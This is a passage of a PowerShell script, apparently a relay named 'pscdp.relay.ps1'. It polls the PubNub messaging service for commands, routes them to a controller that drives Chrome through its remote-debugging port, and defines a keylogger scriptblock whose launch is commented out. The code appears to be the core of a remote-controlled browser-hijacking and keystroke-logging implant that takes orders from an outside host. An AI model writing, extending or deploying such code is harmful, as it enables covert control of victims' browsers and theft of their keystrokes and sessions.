            Log-Msg "Server returned HTTP status code: $($this.response.StatusCode)"
        }

        Log-Msg "Response received! Status: $($this.response.StatusCode). Reading stream into byte array..."
        
        $contentStreamTask = $this.response.Content.ReadAsStreamAsync()
        
        while (-not $contentStreamTask.IsCompleted) {
            Start-Sleep -Milliseconds 50
        }
        
        $stream = $contentStreamTask.Result
        $memoryStream = [System.IO.MemoryStream]::new()
        
        $stream.CopyTo($memoryStream)
        $this.byteArray = $memoryStream.ToArray()
        
        $memoryStream.Dispose()
        $stream.Dispose()
        $this.response.Dispose()

        Log-Msg "Successfully read $($this.byteArray.Length) bytes"
    }

    [hashtable] static ParseResult([byte[]]$byteArray) {
        $jsonPayload = [System.Text.Encoding]::UTF8.GetString($byteArray)

        $tresponse = $null

        try {
            $jsonObj = $jsonPayload | ConvertFrom-Json
            $tresponse = Transform-PSCustomObject $jsonObj
        } catch {

        }

        return $tresponse
    }

    [void] ProcessResponse([hashtable]$response) {
        $this.timetoken = $response.t.t

        Log-Msg "timetoken: $($this.timetoken)"

        if ($response.m.Count -le 0) {
            return
        }

        Log-Msg "response count: $($response.m.Count)"
        
        foreach ($msg in $response.m) {
            $pbmsg = $msg.d | ConvertTo-Json -Compress
            # Log-Msg "New Message Received: $($pbmsg | ConvertTo-Json -Compress)"
            $pbmsg = Transform-PSCustomObject($msg.d)

            if ( $pbmsg['destination'] -eq "BROADCAST" ) {

                if ( ( $pbmsg['source'] -ne $script:scriptfname ) ) {
                    $this.broadcastsin.Add($pbmsg)
                } else {
                    $this.broadcastsout.Add($pbmsg)   
                }
            } 
            
            if ( $pbmsg['destination'] -eq $script:scriptfname ) {
                $this.pbmessagesin.Add($pbmsg)
            } 
            
            if ( $pbmsg['source'] -eq $script:scriptfname ) {
                $this.pbmessagesout.Add($pbmsg)
            }

            if ( $null -ne $this.EventHandler ) {
                $this.EventHandler.Invoke($pbmsg)
            }
        }
    }

    [void] Iterate() {
        $this.LogState()

        $rnd = Get-Random -Minimum 1 -Maximum 501
        if ( $rnd -le 10 ) {
            $this.Broadcast()
        }

        if ( $null -ne $this.sendQueue -and $this.sendQueue.Count -gt 0 ) {
            $msg = $this.sendQueue[0]
            $this.sendQueue.RemoveAt(0)

            $result = $this.PublishMessage($msg)
        }

        $this.Receive()
        $this.ReadResult()

        if ( ! $this.isnewresult ) {
            return
        }

        $ht = [PubNub]::ParseResult($this.byteArray)
        $this.isnewresult = $false
        $this.byteArray = [byte[]]$null
        
        $this.ProcessResponse($ht)
    }

    [void] LogState() {
        $msgstrs = @()
        $msgstrs += "[PubNub]"
        $msgstrs += "[sendQueue: $($this.sendQueue.Count)]"
        $msgstrs += "[msgs in: $($this.pbmessagesin.Count) msgs out: $($this.pbmessagesout.Count)]"
        $msgstrs += "[broadcasts in: $($this.broadcastsin.Count) broadcasts out: $($this.broadcastsout.Count)]"

        $msgstr = $msgstrs -join " "
        Log-Msg $msgstr
    }

    [void] Broadcast() {

        $msg = @{
            builtincmd="SendBroadcast"
            source=$script:scriptfname
            destination="BROADCAST"
            ts=$(Get-Timestamp)
            cmdid=$(Get-Random -Minimum 10000000 -Maximum 100000000)
        }

        $this.SendMessage($msg)
    }
}

<# --- #>

$script:msedge_debugport = 9222
$script:chrome_debugport = 9223

$keyboardlogger = {
    try {
        [PowerShell.KeyLogger]::Main()
    } finally {
        if ($script:SingleInstanceEvent) {
            $script:SingleInstanceEvent.Dispose()
        }
    }
}

# $ps = [powershell]::Create().AddScript($keyboardlogger)
# $asyncResult = $ps.BeginInvoke()

if ( [string]::IsNullOrWhiteSpace($script:scriptfname) ) {
    $script:scriptfname = "pscdp.relay.ps1"
}

$script:pb = [PubNub]::new()
$script:pb.Init()
$script:pb.EventHandler = {
    param([hashtable]$pbmsg)

    $script:clientws = $script:clientit['cdpobj']

    Process-PubNubEvent -Message $pbmsg -cdpobj $script:clientws
}

$script:clientws = [PSCDP]::new($script:chrome_debugport, "clientws")
$script:clientws.ConnectCdp()

$script:wslist = [System.Collections.Generic.Dictionary[string, PSCDP]]::new()

$script:clientit = @{
    "cdpobj" = $script:clientws
    "broadcast" = $false
    "delay" = -1
}

$d = 250
$n = 100
$i = 0

while ( $true ) {

    Log-Msg "new iteration -- $i/$n"

    try {
        $pb.Iterate()
    } catch {
        Log-Msg $_
    }


    try {
        [PSCDP]::Iterate($script:clientit)
    } catch {
        Log-Msg $_
        $cdpobj = $script:clientit['cdpobj']
        $cdpobj.exceptions.Add($_)
        # TODO log report exceptions
    }

    foreach ( $kvp in $script:wslist.GetEnumerator()) {
        try {
            $cdpobj = $kvp.Value
            
            if ( $null -ne $cdpobj ) {
                $cdpobj.Iterate()
            }
        } catch {
            Log-Msg $_
            # TODO create new obj and reset $script:wslist[$kvp.Key] = [PSCDP]::
        }
    }
        
    Start-Sleep -Milliseconds $d
    
    if ( $i -ge $n ) {
        $i = 0
    } else {
        $i++
    }
}

exit

<#
if ( $null -eq $readtask ) {
    $readbuf = [byte[]]::new($bufferSize)
    $readtask = $reader.ReadAsync($readbuf, 0, $bufferSize, [System.Threading.CancellationToken]::None)
}

if ( $null -ne $readtask -and $readtask.IsCompleted ) {
    $bytesRead = $readTask.GetAwaiter().GetResult()
    $message = [System.Text.Encoding]::UTF8.GetString($buffer, 0, $bytesRead)
    $hashobj = ConvertFrom-Json -InputObject $message -AsHashtable
    $sendQueue.Add($hashobj)
    $readtask = $null
}
#>
